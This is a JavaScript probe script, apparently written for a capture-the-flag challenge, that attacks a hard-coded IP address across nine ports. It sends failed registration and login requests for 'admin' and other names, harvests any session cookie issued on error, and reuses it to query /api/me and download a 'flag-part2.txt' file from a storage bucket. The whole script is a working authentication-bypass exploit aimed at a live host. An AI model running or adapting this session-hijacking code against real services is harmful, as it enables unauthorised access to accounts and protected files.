// probe57: 关键假设 —— 错误响应（409/401/400）是否仍然下发 sid（会话在唯一性校验之前创建）
const HOST = '110.42.47.164';
const PORTS = [32042, 32044, 32046, 32052, 32056, 32062, 32071, 32088, 32097];

const raw = async (port, path, opt = {}) => {
  const r = await fetch(`http://${HOST}:${port}${path}`, opt);
  const t = await r.text();
  return { status: r.status, setCookie: r.headers.get('set-cookie'), allHeaders: [...r.headers], text: t };
};

(async () => {
  for (const port of PORTS) {
    console.log(`\n=== ${port}`);
    const cases = [
      ['register existing admin', '/api/register', { username: 'admin', password: 'Hack1234!' }],
      ['register existing admin (num)', '/api/register', { username: 'admin', password: 12345678 }],
      ['register invalid (short)', '/api/register', { username: 'ad', password: 'Hack1234!' }],
      ['register invalid (bad char)', '/api/register', { username: 'ad min', password: 'Hack1234!' }],
      ['register blocked (fs)', '/api/register', { username: 'fs', password: 'Hack1234!' }],
      ['login wrong pass admin', '/api/login', { username: 'admin', password: 'Hack1234!' }],
      ['login nonexistent', '/api/login', { username: 'nobody_zzz9', password: 'Hack1234!' }],
    ];
    for (const [label, path, body] of cases) {
      const r = await raw(port, path, { method: 'POST', headers: { 'content-type': 'application/json' }, body: JSON.stringify(body) });
      const sid = r.setCookie && (r.setCookie.match(/sid=([0-9a-f]{32})/) || [])[1];
      let tag = '';
      if (sid) {
        const m = await fetch(`http://${HOST}:${port}/api/me`, { headers: { cookie: 'sid=' + sid } });
        const mt = await m.text();
        const c = await fetch(`http://${HOST}:${port}/cos/blog-assets-1250000000/flag-part2.txt`, { headers: { cookie: 'sid=' + sid } });
        const ct = await c.text();
        tag = `  SID=${sid.slice(0, 8)}.. me=${m.status}:${mt.slice(0, 80)} cos=${c.status}:${ct.length}`;
        if (c.status === 200) tag += '   >>> FLAGPART2 ' + ct;
      }
      console.log(`  ${label}: ${r.status} cookie=${r.setCookie ? JSON.stringify(r.setCookie) : 'NONE'}${tag}`);
      if (!sid && r.setCookie) console.log('     raw set-cookie:', r.setCookie);
    }
  }
})();
